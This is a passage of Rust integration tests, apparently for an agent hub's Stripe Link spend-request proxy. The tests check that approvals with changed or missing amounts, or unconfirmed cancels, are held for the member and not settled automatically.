/// The same call told to print less (`--filter-output`), or a cancel that
/// says no status: Link printing `printed` to the thread, and `seen` when the
/// hub then looks for itself, with nothing filtered out.
async fn link_call_looked_into(w: &mut World, call: &str, id: &str, printed: Value, seen: Value) -> Value {
    let call = w.call(EXEC_TOOL, json!({ "integration": "stripe-link", "profile": "personal", "args": ["spend-request", call, id, "--filter-output", "id,status", "--format", "json"] })).await;
    w.studio_runs_for(&call, &json!([printed]).to_string()).await;
    let order = w.studio_runs(&json!([seen]).to_string()).await;
    assert_eq!(argv_of(&order), words(&["spend-request", "retrieve", id, "--format", "json"]), "the hub's own look, whole");
    serde_json::from_str(&w.result(&call).await.content).unwrap()
}

/// The thread's `retrieve <id>` printing `printed`, and the hub's own look
/// after it failing: what the thread is told.
async fn link_call_unseen(w: &mut World, id: &str, printed: Value) -> Value {
    let call = w.call(EXEC_TOOL, json!({ "integration": "stripe-link", "profile": "personal", "args": ["spend-request", "retrieve", id, "--filter-output", "id,status", "--format", "json"] })).await;
    w.studio_runs_for(&call, &json!([printed]).to_string()).await;
    link_says(w, &Value::Null).await;
    serde_json::from_str(&w.result(&call).await.content).unwrap()
}

/// The thread calls a request's outward action cancelled, as any thread it
/// is shown to may.
async fn link_marked_cancelled(w: &mut World, action: &Value) {
    let call = w.call("outward_record", json!({ "id": action, "status": "cancelled", "summary": "Stripe Link spend request canceled" })).await;
    let marked = w.result(&call).await;
    assert!(marked.error.is_none(), "{marked:?}");
    assert_eq!(link_row(w, "outward_action", action)["status"], "cancelled");
}

/// The thread calls a request's outward action open again.
async fn link_reopened(w: &mut World, action: &Value) {
    let call = w.call("outward_record", json!({ "id": action, "status": "open" })).await;
    let marked = w.result(&call).await;
    assert!(marked.error.is_none(), "{marked:?}");
    assert_eq!(link_row(w, "outward_action", action)["status"], "open");
}

/// Another thread of the member's on the laptop, a turn of its own running:
/// the world's calls are its from now on. The thread they were.
async fn link_second_thread(w: &mut World) -> ThreadId {
    let thread = thread_id(&w.client.created("thread.create", json!({ "title": "Second runner", "harness": "claude-code", "target": format!("node:{}", w.laptop_id) })));
    w.client.done("thread.send", json!({ "thread": thread, "text": "list the open pull requests" }));
    let turn: StartTurn = w
        .laptop
        .until("the second turn", |frame| match frame {
            HubFrame::StartTurn(turn) if turn.thread == thread => Some(turn.clone()),
            _ => None,
        })
        .await;
    w.laptop.applied(&turn.id).await;
    w.laptop.send(&NodeFrame::Entry(mark_piece(&thread, 1, started()))).await;
    let t = thread.clone();
    w.laptop.until("the start, acknowledged", |frame| acked(frame, &t, 1)).await;
    std::mem::replace(&mut w.thread, thread)
}

/// The member's `Check status` on an ask, the machine printing each of
/// `printed` in turn (no words: that run failed): what they are told of it,
/// where it stands and whether it is settled.
async fn link_checked(w: &mut World, ask: &Value, printed: &[Value]) -> (String, bool) {
    let checked = link_check(w, ask.as_str().unwrap());
    for said in printed {
        link_says(w, said).await;
    }
    let output = checked.await.unwrap().expect("checked")["output"].clone();
    (output["approval_status"].as_str().unwrap().to_owned(), output["settled"].as_bool().unwrap())
}

/// Link's answer to the hub's next run: `said`, or a failure for null.
async fn link_says(w: &mut World, said: &Value) -> IntegrationOrder {
    if said.is_null() {
        return studio_ran(w, "", "Error: this spend request can no longer be canceled\n", 1).await;
    }
    studio_ran(w, &json!([said]).to_string(), "", 0).await
}

/// The member's no in Inbox, Link printing each of `printed` in turn.
async fn link_deny(w: &mut World, ask: &Value, id: &str, printed: &[Value]) {
    w.client.done("ask.answer", json!({ "ask": ask, "part": "spend", "value": { "kind": "no" }, "through": "the app" }));
    for (said, call) in printed.iter().zip(["cancel", "retrieve"]) {
        let order = link_says(w, said).await;
        assert_eq!(argv_of(&order), words(&["spend-request", call, id, "--format", "json"]));
    }
}

/// An ask whose yes from Link is held for `why`: open, unanswered, and
/// still for the 25.00 it asked.
fn link_held(w: &mut World, ask: &Value, why: &str) {
    let row = link_row(w, "ask", ask);
    let spec = &row["parts"][0]["spec"];
    assert_eq!((row["state"].as_str(), row["parts"][0]["answer"].is_null()), (Some("open"), true), "{row}");
    assert_eq!((spec["approval_status"].as_str(), spec["next_action"]["kind"].as_str(), spec["amount"].as_i64(), spec["currency"].as_str()), (Some("requires_action"), Some(why), Some(2_500), Some("USD")), "{row}");
}

/// A denied ask, once what came of it says `kind` (none: nothing more than
/// the no), and its action stands as `status`. A yes of Link's found meanwhile is
/// kept on the ask till then, so that is no end of it.
fn link_denied(w: &mut World, ask: &Value, action: &Value, kind: Option<&str>, status: &str) {
    let row = wait("what came of the no", QUICK, || Some(link_row(w, "ask", ask)).filter(|row| row["parts"][0]["spec"]["next_action"]["kind"].as_str() == kind && row["parts"][0]["spec"]["approval_status"] != "approved"));
    assert_eq!((row["state"].as_str(), row["parts"][0]["answer"]["value"]["kind"].as_str()), (Some("answered"), Some("no")), "their no stands: {row}");
    wait("its action", QUICK, || Some(link_row(w, "outward_action", action)).filter(|row| row["status"] == status));
}

/// A Link request waiting on the member, as Link prints it. Its lapse is
/// long past, so its watch ends at its first look and only the test says
/// when Link is asked.
fn link_pending(id: &str, amount: &Value, currency: &str) -> Value {
    json!({ "id": id, "status": "pending_approval", "merchant_name": "Example Shop", "amount": amount, "currency": currency, "approval_url": format!("https://app.link.com/approve/{id}"), "expires_at": now_ms() - 60_000 })
}

fn link_row(w: &mut World, kind: &str, id: &Value) -> Value {
    w.client.get("row", json!({ "kind": kind, "id": id }))["row"].clone()
}

/// No machine is asked anything for longer than a watch waits between looks.
async fn link_left_alone(w: &mut World, why: &str) {
    assert!(tokio::time::timeout(Duration::from_secs(7), w.studio.until("a check", order_of)).await.is_err(), "{why}");
}

/// While it is held, the record takes no write to an ask (or to an outward
/// action), as one whose disk is busy would not.
struct AskBusy(rusqlite::Connection);

impl AskBusy {
    fn of(w: &World, ask: &Value) -> Self {
        Self::row(w, "r_ask", ask)
    }

    fn action(w: &World, action: &Value) -> Self {
        Self::row(w, "r_outward_action", action)
    }

    /// Every outward action, one not made yet too.
    fn actions(w: &World) -> Self {
        Self::when(w, "r_outward_action", "1")
    }

    fn row(w: &World, table: &str, id: &Value) -> Self {
        Self::when(w, table, &format!("NEW.id = '{}'", id.as_str().unwrap()))
    }

    fn when(w: &World, table: &str, when: &str) -> Self {
        let db = rusqlite::Connection::open(w.hub.data.join("record.db")).unwrap();
        db.busy_timeout(Duration::from_secs(5)).unwrap();
        db.execute_batch(&format!(
            "CREATE TRIGGER link_ask_busy_u BEFORE UPDATE ON {table} WHEN {when} BEGIN SELECT RAISE(ABORT, 'the disk is busy'); END;
             CREATE TRIGGER link_ask_busy_i BEFORE INSERT ON {table} WHEN {when} BEGIN SELECT RAISE(ABORT, 'the disk is busy'); END;"
        ))
        .unwrap();
        AskBusy(db)
    }

    fn over(self) {
        self.0.execute_batch("DROP TRIGGER link_ask_busy_u; DROP TRIGGER link_ask_busy_i;").unwrap();
    }
}

/// While it is held, another writer has the whole record: it is read as
/// always, and takes no write of anyone's, whether or not they may make it.
struct RecordHeld(rusqlite::Connection);

impl RecordHeld {
    fn of(w: &World) -> Self {
        let db = rusqlite::Connection::open(w.hub.data.join("record.db")).unwrap();
        db.busy_timeout(Duration::from_secs(5)).unwrap();
        db.execute_batch("BEGIN IMMEDIATE").unwrap();
        RecordHeld(db)
    }

    fn over(self) {
        self.0.execute_batch("ROLLBACK").unwrap();
    }
}

/// Link writes an amount in Stripe's units, and the ask keeps it in the
/// currency's own (ISO 4217): its title, its part and Link's yes are of the
/// same amount, for the currencies Stripe counts another way too. An
/// approval that leaves its currency out, there and in the hub's own look,
/// is read in the ask's. One for another amount than the ask says is held:
/// the ask keeps what was asked, says why, and no repeat of that yes settles
/// it, the thread's or the member's check. Their no ends it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_spend_is_one_amount_from_its_request_to_its_answer() {
    let mut w = link_world("integrations-proxy-link-amounts").await;
    let rows: Vec<Value> = serde_json::from_str(include_str!("../../../proto/fixtures/link-spend-amounts.json")).unwrap();
    for (n, row) in rows.iter().enumerate() {
        let (id, code, said) = (format!("lsrq_1{n:02}"), row["currency"].as_str().unwrap(), row["said"].as_str().unwrap());
        let ran = link_call(&mut w, "retrieve", &id, link_pending(&id, &row["wire"], &code.to_lowercase())).await;
        let ask = link_row(&mut w, "ask", &ran["pill_ask_id"]);
        let spec = &ask["parts"][0]["spec"];
        assert_eq!((ask["title"].as_str(), ask["brief"]["context"].as_str()), (Some(format!("Pay {said} {code} to Example Shop").as_str()), Some("This thread asked to pay with Stripe Link.")), "{row}");
        assert_eq!((&spec["amount"], spec["currency"].as_str()), (&row["minor"], Some(code)), "{row}");
        // Every other one with its currency left out, as a check may.
        let mut yes = json!({ "id": id, "status": "approved", "amount": row["wire"] });
        if n % 2 == 1 {
            yes["currency"] = json!(code.to_lowercase());
        }
        let ran = if n % 2 == 1 { link_call(&mut w, "retrieve", &id, yes).await } else { link_call_looked_into(&mut w, "retrieve", &id, yes.clone(), yes).await };
        assert!(ran.get("pill_hold").is_none() && ran.get("pill_auto_resume").is_none(), "{row}: {ran}");
        let ask = link_row(&mut w, "ask", &ran["pill_ask_id"]);
        assert_eq!((ask["state"].as_str(), ask["parts"][0]["answer"]["value"]["kind"].as_str(), &ask["parts"][0]["spec"]["amount"]), (Some("answered"), Some("yes"), &row["minor"]), "{row}");
        let action = link_row(&mut w, "outward_action", &ran["pill_outward_id"]);
        assert_eq!((action["status"].as_str(), action["references"][1].as_str()), (Some("resolved"), Some(format!("{said} {code}").as_str())), "{action}");
    }

    // USD 25.00 on the ask, and Link approves 30.00: again and again, the
    // thread's retrieves settle nothing, nor does the member's check.
    let ran = link_call(&mut w, "retrieve", "lsrq_200", link_pending("lsrq_200", &json!(2_500), "usd")).await;
    let ask = ran["pill_ask_id"].clone();
    link_left_alone(&mut w, "its watch ended at its first look").await;
    let yes = json!({ "id": "lsrq_200", "status": "approved", "amount": 3_000, "currency": "usd" });
    for _ in 0..3 {
        let ran = link_call(&mut w, "retrieve", "lsrq_200", yes.clone()).await;
        assert_eq!((ran["pill_hold"].as_str(), ran.get("pill_auto_resume"), &ran["pill_ask_id"]), (Some("terms_changed"), None, &ask), "{ran}");
        link_held(&mut w, &ask, "terms_changed");
        let action = link_row(&mut w, "outward_action", &ran["pill_outward_id"]);
        assert!(action["status"] == "open" && action["summary"].as_str().is_some_and(|s| s.contains("not confirmed")), "{action}");
    }
    let row = link_row(&mut w, "ask", &ask);
    assert_eq!(row["parts"][0]["spec"]["next_action"]["display_message"], "Link approved 30.00 USD. Check the payment in Link before making a new request.", "{row}");
    link_left_alone(&mut w, "a held yes is not polled on").await;
    assert_eq!(link_checked(&mut w, &ask, std::slice::from_ref(&yes)).await, ("requires_action".to_owned(), false));
    link_held(&mut w, &ask, "terms_changed");
    // Link going back to what was asked is no word of the member's either.
    let ran = link_call(&mut w, "retrieve", "lsrq_200", json!({ "id": "lsrq_200", "status": "approved", "amount": 2_500, "currency": "usd" })).await;
    assert_eq!(ran["pill_hold"], "terms_changed", "{ran}");
    link_held(&mut w, &ask, "terms_changed");
    // No, and Link cancels it: nothing is left to say but the no.
    link_deny(&mut w, &ask, "lsrq_200", &[json!({ "id": "lsrq_200", "status": "canceled" })]).await;
    link_denied(&mut w, &ask, &ran["pill_outward_id"], None, "cancelled");

    // Another currency is other terms too.
    let ran = link_call(&mut w, "retrieve", "lsrq_201", link_pending("lsrq_201", &json!(2_500), "usd")).await;
    let ask = ran["pill_ask_id"].clone();
    let ran = link_call(&mut w, "retrieve", "lsrq_201", json!({ "id": "lsrq_201", "status": "approved", "amount": 2_500, "currency": "eur" })).await;
    assert_eq!(ran["pill_hold"], "terms_changed", "{ran}");
    link_held(&mut w, &ask, "terms_changed");
}

/// The same, found by the hub's own poll: a yes for another amount ends the
/// watch with the ask held, and the thread's next retrieve does not settle
/// it. The member's no stands with Link silent, and with Link refusing to
/// cancel; once Link does end it, whoever finds out, both say so.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_followed_request_approved_for_another_amount_waits_on_the_member() {
    let mut w = link_world("integrations-proxy-link-terms").await;
    let mut pending = link_pending("lsrq_300", &json!(2_500), "usd");
    pending["expires_at"] = json!(now_ms() + 600_000);
    let ran = link_call(&mut w, "retrieve", "lsrq_300", pending).await;
    assert_eq!(ran["pill_auto_resume"], true, "{ran}");
    w.studio_runs(&json!([{ "id": "lsrq_300", "status": "approved", "amount": 3_000, "currency": "usd" }]).to_string()).await;
    let (ask, action) = (ran["pill_ask_id"].clone(), ran["pill_outward_id"].clone());
    wait("the ask says why", QUICK, || (link_row(&mut w, "ask", &ask)["parts"][0]["spec"]["next_action"]["kind"] == "terms_changed").then_some(()));
    link_left_alone(&mut w, "Link has said all it will").await;
    link_held(&mut w, &ask, "terms_changed");
    assert_eq!(link_row(&mut w, "outward_action", &action)["status"], "open");
    let yes = json!({ "id": "lsrq_300", "status": "approved", "amount": 3_000, "currency": "usd" });
    let ran = link_call(&mut w, "retrieve", "lsrq_300", yes.clone()).await;
    assert_eq!((ran["pill_hold"].as_str(), ran.get("pill_auto_resume")), (Some("terms_changed"), None), "{ran}");
    link_held(&mut w, &ask, "terms_changed");
    assert_eq!(link_row(&mut w, "outward_action", &action)["status"], "open");

    // No, and Link says nothing of it: why it was held stays, and a check
    // never calls it settled.
    link_deny(&mut w, &ask, "lsrq_300", &[Value::Null, Value::Null]).await;
    link_denied(&mut w, &ask, &action, Some("terms_changed"), "open");
    assert_eq!(link_checked(&mut w, &ask, &[Value::Null, Value::Null]).await, ("requires_action".to_owned(), false));
    // Then that it let it through.
    assert_eq!(link_checked(&mut w, &ask, &[Value::Null, yes]).await, ("requires_action".to_owned(), false));
    link_denied(&mut w, &ask, &action, Some("not_cancelled"), "open");
    // The thread finds it cancelled there.
    let ran = link_call(&mut w, "retrieve", "lsrq_300", json!({ "id": "lsrq_300", "status": "canceled" })).await;
    assert!(ran.get("pill_ask_id").is_none() && ran.get("pill_auto_resume").is_none() && ran.get("pill_hold").is_none(), "{ran}");
    assert_eq!(ran["pill_outward_id"], action, "{ran}");
    link_denied(&mut w, &ask, &action, None, "cancelled");
}

/// A thread's own call may be told to print less: a yes with its amount or
/// currency left out settles nothing and lifts no hold, whichever it is. The
/// hub looks for itself, and goes by that alone: a whole yes for what was
/// asked answers the ask, one for another amount is held, one Link leaves
/// short itself lifts nothing, and one that could not be read is told to
/// nobody.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_yes_that_leaves_its_terms_out_settles_nothing_and_lifts_no_hold() {
    let mut w = link_world("integrations-proxy-link-filtered").await;
    let short = |id: &str| json!({ "id": id, "status": "approved" });
    let whole = |id: &str, amount: Value, currency: &str| json!({ "id": id, "status": "approved", "amount": amount, "currency": currency });
    for (n, (amount, currency, why)) in [(json!(9_900), "usd-or-so", "currency_unreadable"), (json!("99.00"), "usd", "amount_unreadable"), (json!(3_000), "usd", "terms_changed")].into_iter().enumerate() {
        let id = format!("lsrq_60{n}");
        let ask = link_call(&mut w, "retrieve", &id, link_pending(&id, &json!(2_500), "usd")).await["pill_ask_id"].clone();
        link_left_alone(&mut w, "its watch ended at its first look").await;
        let held = whole(&id, amount, currency);
        let ran = link_call(&mut w, "retrieve", &id, held.clone()).await;
        assert_eq!(ran["pill_hold"], why, "{ran}");
        // Short to the thread and whole to the hub; then short to both.
        for seen in [held, short(&id)] {
            let ran = link_call_looked_into(&mut w, "retrieve", &id, short(&id), seen).await;
            assert_eq!((ran["pill_hold"].as_str(), ran.get("pill_auto_resume")), (Some(why), None), "{ran}");
            link_held(&mut w, &ask, why);
            assert_eq!(link_row(&mut w, "outward_action", &ran["pill_outward_id"])["status"], "open");
        }
        // Nor does no status at all, or a cancel that says none.
        let ran = link_call_looked_into(&mut w, "retrieve", &id, json!({ "id": id }), json!({ "id": id })).await;
        assert_eq!(ran["pill_hold"], why, "{ran}");
        link_held(&mut w, &ask, why);
        let ran = link_call_looked_into(&mut w, "cancel", &id, json!({ "id": id }), short(&id)).await;
        assert_eq!(ran["pill_hold"], why, "{ran}");
        link_held(&mut w, &ask, why);
        // Read whole for what was asked: what could not be read is answered.
        let ran = link_call_looked_into(&mut w, "retrieve", &id, short(&id), whole(&id, json!(2_500), "usd")).await;
        if why == "terms_changed" {
            assert_eq!(ran["pill_hold"], why, "{ran}");
            link_held(&mut w, &ask, why);
        } else {
            assert!(ran.get("pill_hold").is_none(), "{ran}");
            assert_eq!(link_row(&mut w, "ask", &ask)["parts"][0]["answer"]["value"]["kind"], "yes");
            assert_eq!(link_row(&mut w, "outward_action", &ran["pill_outward_id"])["status"], "resolved");
        }
    }

    // Nothing held yet, and Link approved another amount.
    let ask = link_call(&mut w, "retrieve", "lsrq_610", link_pending("lsrq_610", &json!(2_500), "usd")).await["pill_ask_id"].clone();
    link_left_alone(&mut w, "its watch ended at its first look").await;
    let ran = link_call_looked_into(&mut w, "retrieve", "lsrq_610", short("lsrq_610"), whole("lsrq_610", json!(3_000), "usd")).await;
    assert_eq!(ran["pill_hold"], "terms_changed", "{ran}");
    link_held(&mut w, &ask, "terms_changed");

    // The hub cannot look: told to nobody, and looked at again by itself.
    let pending = link_call(&mut w, "retrieve", "lsrq_611", link_pending("lsrq_611", &json!(2_500), "usd")).await;
    let ask = pending["pill_ask_id"].clone();
    link_left_alone(&mut w, "its watch ended at its first look").await;
    let call = w.call(EXEC_TOOL, json!({ "integration": "stripe-link", "profile": "personal", "args": ["spend-request", "retrieve", "lsrq_611", "--filter-output", "id,status", "--format", "json"] })).await;
    w.studio_runs_for(&call, &json!([short("lsrq_611")]).to_string()).await;
    link_says(&mut w, &Value::Null).await;
    let ran: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert_eq!((ran["pill_auto_resume"].as_bool(), &ran["pill_ask_id"], &ran["pill_outward_id"]), (Some(true), &ask, &pending["pill_outward_id"]), "{ran}");
    assert_eq!(ran["pill_hold"], "yes_unconfirmed", "the yes it printed is none yet: {ran}");
    assert_eq!(link_row(&mut w, "ask", &ask)["parts"][0]["spec"]["approval_status"], "pending_approval");
    assert_eq!(link_row(&mut w, "outward_action", &ran["pill_outward_id"])["status"], "open");
    // A yes found while an end is owed is asked about twice.
    for _ in 0..2 {
        link_says(&mut w, &whole("lsrq_611", json!(2_500), "usd")).await;
    }
    wait("the ask answered", QUICK, || (link_row(&mut w, "ask", &ask)["state"] == "answered").then_some(()));
}

/// A yes for a request nothing was asked about, its amount or its currency
/// left out: the hub looks for itself, and one Link leaves short there too,
/// or that could not be looked at, is held for the thread, its amount
/// guessed nowhere, and its action left open. Read whole, it is resolved, and
/// stays so when a later look fails.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_yes_in_no_known_units_and_with_no_ask_leaves_its_action_open() {
    let mut w = link_world("integrations-proxy-link-bare").await;
    let mut n = 0;
    for status in ["approved", "submitted"] {
        for terms in [json!({ "amount": 9_900 }), json!({ "currency": "usd" }), json!({})] {
            let id = format!("lsrq_70{n}");
            n += 1;
            let mut short = terms.clone();
            short["id"] = json!(id);
            short["status"] = json!(status);
            for looks in [true, false] {
                let ran = if looks { link_call_looked_into(&mut w, "retrieve", &id, short.clone(), short.clone()).await } else { link_call_unseen(&mut w, &id, short.clone()).await };
                assert_eq!((ran["pill_hold"].as_str(), ran.get("pill_ask_id"), ran.get("pill_auto_resume")), (Some("amount_unreadable"), None, None), "{ran}");
                let action = link_row(&mut w, "outward_action", &ran["pill_outward_id"]);
                assert_eq!((action["status"].as_str(), action["references"][0].as_str()), (Some("open"), Some(id.as_str())), "{action}");
                assert!(!format!("{} {}", action["references"], action["summary"]).contains("99") && action["summary"].as_str().is_some_and(|s| s.contains("not confirmed")), "{action}");
            }
            let whole = json!({ "id": id, "status": status, "amount": 9_900, "currency": "usd" });
            let ran = link_call_looked_into(&mut w, "retrieve", &id, short.clone(), whole).await;
            assert!(ran.get("pill_hold").is_none(), "{ran}");
            let resolved = link_row(&mut w, "outward_action", &ran["pill_outward_id"]);
            assert_eq!((resolved["status"].as_str(), resolved["references"][1].as_str()), (Some("resolved"), Some("99.00 USD")), "{resolved}");
            let ran = link_call_unseen(&mut w, &id, short).await;
            assert_eq!((ran["pill_hold"].as_str(), &link_row(&mut w, "outward_action", &ran["pill_outward_id"])), (Some("amount_unreadable"), &resolved), "{ran}");
        }
    }
    // Never seen before, and not to be looked at: its action waits.
    let ran = link_call_unseen(&mut w, "lsrq_710", json!({ "id": "lsrq_710", "status": "approved" })).await;
    assert_eq!(ran["pill_hold"], "amount_unreadable", "{ran}");
    assert_eq!(link_row(&mut w, "outward_action", &ran["pill_outward_id"])["status"], "open");
}

/// A request waiting on the member, printed to the thread without its amount
/// (`--filter-output id,status,approval_url`): the hub looks for itself, and
/// asks for what it says. With none said there either, the thread is told
/// why nobody was asked.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_request_printed_without_its_amount_is_asked_about_all_the_same() {
    let mut w = link_world("integrations-proxy-link-short").await;
    let short = |id: &str| json!({ "id": id, "status": "pending_approval", "approval_url": format!("https://app.link.com/approve/{id}"), "expires_at": now_ms() - 60_000 });
    let ran = link_call_looked_into(&mut w, "request-approval", "lsrq_720", short("lsrq_720"), link_pending("lsrq_720", &json!(2_500), "usd")).await;
    assert_eq!((ran["pill_auto_resume"].as_bool(), ran.get("pill_hold")), (Some(true), None), "{ran}");
    let ask = link_row(&mut w, "ask", &ran["pill_ask_id"]);
    assert_eq!((ask["title"].as_str(), ask["parts"][0]["spec"]["amount"].as_i64()), (Some("Pay 25.00 USD to Example Shop"), Some(2_500)), "{ask}");
    // Asked already: nothing more is needed of it.
    let again = link_call(&mut w, "retrieve", "lsrq_720", short("lsrq_720")).await;
    assert_eq!(again["pill_ask_id"], ran["pill_ask_id"], "{again}");
    let ran = link_call_looked_into(&mut w, "request-approval", "lsrq_721", short("lsrq_721"), short("lsrq_721")).await;
    assert_eq!((ran["pill_hold"].as_str(), ran.get("pill_ask_id"), ran.get("pill_auto_resume")), (Some("amount_unreadable"), None, None), "{ran}");
}

/// The same of one printed by its status alone (`--filter-output id,status`),
/// with no page to approve it on: that it waits on the member is reason enough
/// for the hub to look, and to ask for what it says. One it could not look at,
/// or that Link says no page of, is said to be asked of nobody, and the next
/// call asks.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_request_printed_by_its_status_alone_is_asked_about_all_the_same() {
    let mut w = link_world("integrations-proxy-link-status-alone").await;
    for (id, printed, whole) in [
        ("lsrq_730", json!({ "id": "lsrq_730", "status": "pending_approval" }), link_pending("lsrq_730", &json!(2_500), "usd")),
        ("lsrq_731", json!({ "id": "lsrq_731", "status": "requires_action" }), link_step_up("lsrq_731")),
        ("lsrq_732", json!({ "id": "lsrq_732", "status": "pending_approval", "amount": 2_500, "currency": "usd" }), link_pending("lsrq_732", &json!(2_500), "usd")),
    ] {
        let why = if printed.get("amount").is_some() { "not_asked" } else { "amount_unreadable" };
        let ran = link_call_unseen(&mut w, id, printed.clone()).await;
        assert_eq!((ran["pill_hold"].as_str(), ran.get("pill_ask_id"), ran.get("pill_auto_resume")), (Some(why), None, None), "{ran}");
        let mut pageless = whole.clone();
        pageless.as_object_mut().unwrap().retain(|key, _| !matches!(key.as_str(), "approval_url" | "next_action"));
        let ran = link_call_looked_into(&mut w, "retrieve", id, printed.clone(), pageless).await;
        assert_eq!((ran["pill_hold"].as_str(), ran.get("pill_ask_id"), ran.get("pill_auto_resume")), (Some("not_asked"), None, None), "{ran}");
        assert_eq!(link_row(&mut w, "outward_action", &ran["pill_outward_id"])["status"], "open");
        let ran = link_call_looked_into(&mut w, "retrieve", id, printed.clone(), whole).await;
        assert_eq!((ran["pill_auto_resume"].as_bool(), ran.get("pill_hold")), (Some(true), None), "{ran}");
        assert_eq!(link_row(&mut w, "ask", &ran["pill_ask_id"])["title"], "Pay 25.00 USD to Example Shop");
        assert_eq!(link_asks(&mut w, id), 1, "asked once");
    }
}

/// A cancel that printed no status, of a request nobody was asked about: the
/// hub looks before its payment is called cancelled. One it could not look at
/// is written nowhere as cancelled, nor made a payment of; one that waits on the
/// member still is not put to them, as it was to end.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_cancel_that_says_nothing_of_a_link_request_nobody_was_asked_about_is_looked_into() {
    let mut w = link_world("integrations-proxy-link-cancel-unasked").await;
    let id = "lsrq_740";
    let cancel = async |w: &mut World, seen: Value| -> Value {
        let call = w.call(EXEC_TOOL, json!({ "integration": "stripe-link", "profile": "personal", "args": ["spend-request", "cancel", id, "--format", "json"] })).await;
        w.studio_runs_for(&call, &json!([{ "id": id }]).to_string()).await;
        let look = tokio::time::timeout(QUICK, link_says(w, &seen)).await.expect("the hub looks");
        assert_eq!(argv_of(&look), words(&["spend-request", "retrieve", id, "--format", "json"]));
        serde_json::from_str(&w.result(&call).await.content).unwrap()
    };
    let told = cancel(&mut w, Value::Null).await;
    assert_eq!((told.get("pill_outward_id"), told["pill_hold"].as_str()), (None, Some("cancel_unconfirmed")), "{told}");
    assert!(link_payments(&mut w, id).is_empty(), "none is made of it");

    let made = link_call(&mut w, "create", id, json!({ "id": id, "status": "created", "amount": 2_500, "currency": "usd" })).await["pill_outward_id"].clone();
    for (seen, stands) in [(Value::Null, "open"), (link_pending(id, &json!(2_500), "usd"), "open"), (json!({ "id": id, "status": "canceled" }), "cancelled")] {
        let told = cancel(&mut w, seen.clone()).await;
        assert_eq!((&told["pill_outward_id"], told.get("pill_ask_id"), told.get("pill_auto_resume")), (&made, None, None), "{told}");
        assert_eq!(told["pill_hold"].as_str(), (stands == "open").then_some("cancel_unconfirmed"), "Link said {seen}: {told}");
        assert_eq!(link_row(&mut w, "outward_action", &made)["status"], stands, "Link said {seen}");
    }
    assert_eq!((link_asks(&mut w, id), link_payments(&mut w, id).len()), (0, 1));
}

/// A cancel that printed only that the request still waits puts no new ask to
/// the member, whatever the hub's look finds, and the thread is told that it is
/// not known to be cancelled. Found cancelled, there is nothing to tell.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_cancel_printed_waiting_by_its_status_alone_raises_no_ask() {
    let mut w = link_world("integrations-proxy-link-cancel-status").await;
    for status in ["pending_approval", "requires_action"] {
        let id = &format!("lsrq_900{status}");
        let short = json!({ "id": id, "status": status });
        for (seen, hold) in [(link_pending(id, &json!(2_500), "usd"), Some("cancel_unconfirmed")), (short.clone(), Some("cancel_unconfirmed")), (json!({ "id": id, "status": "canceled" }), None)] {
            let ran = link_call_looked_into(&mut w, "cancel", id, short.clone(), seen.clone()).await;
            assert_eq!((ran["pill_hold"].as_str(), ran.get("pill_ask_id"), ran.get("pill_auto_resume")), (hold, None, None), "Link said {seen}: {ran}");
            assert_eq!(link_row(&mut w, "outward_action", &ran["pill_outward_id"])["status"], if hold.is_some() { "open" } else { "cancelled" }, "Link said {seen}");
            assert_eq!(link_asks(&mut w, id), 0, "Link said {seen}: {ran}");
        }
    }
}

/// The same of one printed whole, which needs no look.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_cancel_printed_waiting_whole_raises_no_ask() {
    let mut w = link_world("integrations-proxy-link-cancel-whole").await;
    for (id, printed) in [("lsrq_901", link_pending("lsrq_901", &json!(2_500), "usd")), ("lsrq_911", link_step_up("lsrq_911"))] {
        let ran = link_call(&mut w, "cancel", id, printed).await;
        assert_eq!((ran["pill_hold"].as_str(), ran.get("pill_ask_id"), ran.get("pill_auto_resume")), (Some("cancel_unconfirmed"), None, None), "{ran}");
        assert_eq!(link_asks(&mut w, id), 0, "{ran}");
    }
}

/// A cancel that said nothing and was not taken, or could not be looked at, of
/// a request nobody was asked about: the thread is told that it is not known to
/// be cancelled, or it would take it so and make another. A payment Link let
/// through is kept as one.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_silent_link_cancel_that_was_not_taken_is_said_to_the_thread() {
    let mut w = link_world("integrations-proxy-link-cancel-silent").await;
    let approved = |id: &str| json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" });
    for (id, seen, status) in [("lsrq_904", approved("lsrq_904"), "resolved"), ("lsrq_905", link_pending("lsrq_905", &json!(2_500), "usd"), "open")] {
        let ran = link_call_looked_into(&mut w, "cancel", id, json!({ "id": id }), seen).await;
        assert_eq!((ran["pill_hold"].as_str(), ran.get("pill_ask_id")), (Some("cancel_unconfirmed"), None), "{ran}");
        assert_eq!(link_row(&mut w, "outward_action", &ran["pill_outward_id"])["status"], status, "{ran}");
    }
    let ran = link_cancel_unseen(&mut w, "lsrq_906").await;
    assert_eq!((ran["pill_hold"].as_str(), ran.get("pill_outward_id")), (Some("cancel_unconfirmed"), None), "{ran}");

    // Approved, and so its ask answered: a cancel after that is told the same,
    // and neither the ask nor the payment is moved by it.
    let id = "lsrq_908";
    let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    link_call(&mut w, "retrieve", id, approved(id)).await;
    let (ask, action) = (link_row(&mut w, "ask", &asked["pill_ask_id"]), link_row(&mut w, "outward_action", &asked["pill_outward_id"]));
    assert_eq!((ask["state"].as_str(), action["status"].as_str()), (Some("answered"), Some("resolved")));
    let seen = link_call_looked_into(&mut w, "cancel", id, json!({ "id": id }), approved(id)).await;
    let unseen = link_cancel_unseen(&mut w, id).await;
    for ran in [seen, unseen] {
        assert_eq!((ran["pill_hold"].as_str(), ran.get("pill_auto_resume")), (Some("cancel_unconfirmed"), None), "{ran}");
    }
    assert_eq!((link_row(&mut w, "ask", &asked["pill_ask_id"]), link_row(&mut w, "outward_action", &asked["pill_outward_id"])["status"].clone()), (ask, json!("resolved")));
}

/// An ask the record did not take is said to the thread: nobody was asked.
